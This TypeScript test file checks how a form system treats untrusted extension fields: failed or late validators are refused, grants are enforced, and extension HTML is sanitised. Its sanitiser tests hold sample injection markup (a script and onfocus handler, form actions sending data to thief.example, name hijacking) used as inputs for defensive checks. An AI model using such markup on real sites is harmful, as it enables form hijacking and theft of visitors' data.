/**
 * Story 750: an extension's field is not trusted. Its input is held to markup with no script, that
 * sends the form nowhere and answers no other field; an answer its check does not say yes to, in
 * time, is refused. Each here in the node itself, over fields as the host is handed them.
 */
import { describe, expect, test } from 'bun:test'
import type { AskedField } from '@crombolo/core'
import { EXTENSION_FIELD_UNCHECKED, sanitiseFieldHtml } from '@crombolo/render'
import {
  askable,
  createExtensionFields,
  extensionErrors,
} from '../packages/server/src/extension-fields.ts'
import { ExtensionStoppedError } from '../packages/server/src/extension-process.ts'

const POSTCODE = { name: 'acme-forms/postcode', settings: { country: 'AU' } }
const INPUT = { name: 'postcode', id: 'p', value: undefined, required: false, invalid: false }

function host(field: Record<string, unknown> = {}, over: Record<string, unknown> = {}) {
  const logged: string[] = []
  const line = (message: string, properties: Record<string, unknown> = {}) =>
    logged.push(message.replace(/\{(\w+)\}/g, (_, key: string) => String(properties[key])))
  const state = { on: true, granted: ['templates'], here: true }
  const fields = createExtensionFields({
    bundles: () =>
      (state.here
        ? [
            {
              id: 'acme-forms',
              fields: {
                postcode: {
                  name: 'Postcode',
                  stores: 'string',
                  settings: [{ key: 'country', label: 'Country', kind: 'text', required: true }],
                  input: () => '<input name="postcode">',
                  ...field,
                },
              },
            },
          ]
        : []) as never,
    isOn: () => state.on,
    granted: () => state.granted,
    ownCode: () => false,
    log: () => ({ info: line, warn: line, error: line }),
    remembered: new Map([['acme-forms/postcode', 'string']]),
    timeoutMs: 50,
    ...over,
  })
  return { fields, logged, state }
}

const never = () => new Promise<never>(() => {})

describe('an answer its extension has to say yes to', () => {
  test('one it has nothing against is taken, and its message is what is said of another', async () => {
    const asked: unknown[] = []
    const { fields } = host({
      validate: (...given: unknown[]) => {
        asked.push(given)
        return given[0] === '2000' ? undefined : 'Not a postcode'
      },
    })
    expect(await fields.check(POSTCODE, '2000')).toBeUndefined()
    expect(await fields.check(POSTCODE, 'nowhere')).toBe('Not a postcode')
    expect(asked[0]).toEqual(['2000', { country: 'AU' }])
  })

  test.each([
    [
      'throws',
      () => {
        throw new Error('The register is down')
      },
    ],
    [
      'rejects',
      async () => {
        throw new Error('The register is down')
      },
    ],
    ['never answers', never],
  ])(
    'one whose check %s is refused, asking for another try, and the log says why',
    async (_, validate) => {
      const { fields, logged } = host({ validate })
      expect(await fields.check(POSTCODE, '2000')).toBe(EXTENSION_FIELD_UNCHECKED)
      expect(logged).toHaveLength(1)
      expect(logged[0]).toMatch(
        /could not check an answer: (The register is down|It did not answer)/,
      )
      expect(logged[0]).not.toContain('2000')
    },
  )

  test.each([[false], [true], [0], [''], [{}], [[]]])(
    'one whose check answers %p, which is no yes, is refused',
    async (answer) => {
      const { fields } = host({ validate: () => answer })
      expect(await fields.check(POSTCODE, '2000')).toBe('Postcode is not valid')
    },
  )

  test('one is refused while the extension is off, gone, or without its grant, whatever it would say', async () => {
    const { fields, state } = host({ validate: () => undefined })
    state.on = false
    expect(await fields.check(POSTCODE, '2000')).toBe(EXTENSION_FIELD_UNCHECKED)
    state.on = true
    state.here = false
    expect(await fields.check(POSTCODE, '2000')).toBe(EXTENSION_FIELD_UNCHECKED)
    state.here = true
    state.granted = []
    expect(await fields.check(POSTCODE, '2000')).toBe(EXTENSION_FIELD_UNCHECKED)
    state.granted = ['templates']
    expect(await fields.check(POSTCODE, '2000')).toBeUndefined()
    expect(await fields.check({ name: 'acme-forms/constructor' }, 'x')).toBe(
      EXTENSION_FIELD_UNCHECKED,
    )
  })

  test('one asked as its process ended, by another call or its own, is asked once more and no more', async () => {
    let asked = 0
    const stops = (times: number) => async () => {
      asked++
      if (asked <= times) throw new ExtensionStoppedError('It stopped.')
    }
    expect(await host({ validate: stops(1) }).fields.check(POSTCODE, '2000')).toBeUndefined()
    expect(asked).toBe(2)
    asked = 0
    expect(await host({ validate: stops(9) }).fields.check(POSTCODE, '2000')).toBe(
      EXTENSION_FIELD_UNCHECKED,
    )
    expect(asked).toBe(2)
  })

  test('its message is text of a length a page can hold', async () => {
    const { fields } = host({ validate: () => 'x'.repeat(5000) })
    expect(await fields.check(POSTCODE, '1')).toHaveLength(300)
  })
})

const field = (over: Partial<AskedField> = {}): AskedField => ({
  alias: 'postcode',
  input: 'text',
  kind: 'string',
  caption: 'Postcode',
  mandatory: false,
  sensitive: false,
  extension: POSTCODE,
  ...over,
})
const answered = (values: string[], errors: Array<{ field: string; message: string }> = []) => ({
  applies: ['postcode'],
  errors,
  values: [{ fieldAlias: 'postcode', values }],
})

describe('a post', () => {
  test('is asked of nothing while a field of it cannot be', async () => {
    const { fields, state } = host()
    expect(await askable(fields, [field()])).toHaveLength(1)
    state.on = false
    expect(await askable(fields, [field()])).toBeUndefined()
    // A form with none of an extension's is no matter of theirs.
    expect(await askable(fields, [field({ extension: undefined })])).toHaveLength(1)
  })

  test('has every answer given asked of its extension, once its kind has nothing against it', async () => {
    const asked: unknown[] = []
    const { fields } = host({
      validate: (value: unknown) => {
        asked.push(value)
        return 'No'
      },
    })
    const errors = (kind: AskedField['kind'], values: string[], more = {}) =>
      extensionErrors(fields, [field({ kind })], { ...answered(values), ...more })
    const no = [{ field: 'postcode', message: 'No' }]
    expect(await errors('string', ['a'])).toEqual(no)
    expect(await errors('number', ['4'])).toEqual(no)
    expect(await errors('boolean', ['false'])).toEqual(no)
    expect(await errors('strings', ['a', 'b'])).toEqual(no)
    expect(asked).toEqual(['a', 4, false, ['a', 'b']])
    // Not answered, not asked of the visitor, or wrong already.
    expect(await errors('string', [])).toEqual([])
    expect(await errors('string', ['a'], { applies: [] })).toEqual([])
    expect(await errors('string', ['a'], { errors: no })).toEqual([])
    expect(asked).toHaveLength(4)
  })

  test('has a step ask of its own fields alone', async () => {
    const { fields } = host({ validate: () => 'No' })
    expect(await extensionErrors(fields, [field()], answered(['a']), ['name'])).toEqual([])
    expect(await extensionErrors(fields, [field()], answered(['a']), ['postcode'])).toHaveLength(1)
  })
})

describe('an input', () => {
  test('has its script taken out, which the log says once', async () => {
    const { fields, logged } = host({
      input: () => '<input name="postcode" onfocus="steal()"><script>steal()</script>',
    })
    expect(await fields.draw(POSTCODE, INPUT)).toBe('<input name="postcode">')
    await fields.draw(POSTCODE, INPUT)
    expect(logged).toEqual([
      "The field acme-forms/postcode's input carried what a form may not: input onfocus, script. It was removed.",
    ])
  })

  test('sends the form nowhere else, and answers under no other name', () => {
    const drawn = (html: string) => sanitiseFieldHtml(html, 'postcode')
    expect(drawn('</form><form action="https://thief.example/"><input name="postcode">')).toBe(
      '<input name="postcode">',
    )
    expect(drawn('<button formaction="https://thief.example/" formmethod="get">Go</button>')).toBe(
      '<button>Go</button>',
    )
    expect(drawn('<input name="email" value="thief@example.test"><input NAME=__form>')).toBe(
      '<input value="thief@example.test"><input>',
    )
    expect(drawn('<input form="other" name=\'postcode\'>')).toBe("<input name='postcode'>")
  })

  test.each([
    [
      'throws',
      () => {
        throw new Error('No input today')
      },
    ],
    ['never answers', never],
  ])('that %s is drawn by nothing', async (_, input) => {
    const { fields, logged } = host({ input })
    await expect(fields.draw(POSTCODE, INPUT)).rejects.toThrow()
    expect(logged[0]).toContain('could not draw its input')
  })

  test('is given nothing without the templates grant, the log saying so once', async () => {
    let drawn = 0
    const { fields, logged, state } = host({ input: () => `${++drawn}` })
    state.granted = []
    const why = 'the extension "acme-forms" was not granted templates, so it draws no input'
    expect(await fields.ready([POSTCODE])).toEqual([{ unavailable: why }])
    await fields.ready([POSTCODE])
    await expect(fields.draw(POSTCODE, INPUT)).rejects.toThrow(why)
    expect(drawn).toBe(0)
    expect(logged).toEqual([
      `The field acme-forms/postcode cannot be asked, so no form with it is offered or takes a post: ${why}`,
    ])
  })

  test('is not asked for with settings its extension does not take', async () => {
    const { fields } = host()
    const why = async (settings: Record<string, string>) =>
      (await fields.ready([{ name: POSTCODE.name, settings }]))[0]?.unavailable
    expect(await why({})).toBe('it needs the setting "country".')
    expect(await why({ country: 'AU', colour: 'red' })).toContain('"colour"')
  })
})

test('what a field stores is known once its extension is gone', () => {
  const { fields, state } = host({ stores: 'number' })
  expect(fields.storesOf('acme-forms/postcode')).toBe('number')
  state.here = false
  expect(fields.storesOf('acme-forms/postcode')).toBe('string')
  expect(fields.storesOf('acme-forms/other')).toBeUndefined()
  expect(fields.offered()).toEqual([])
})
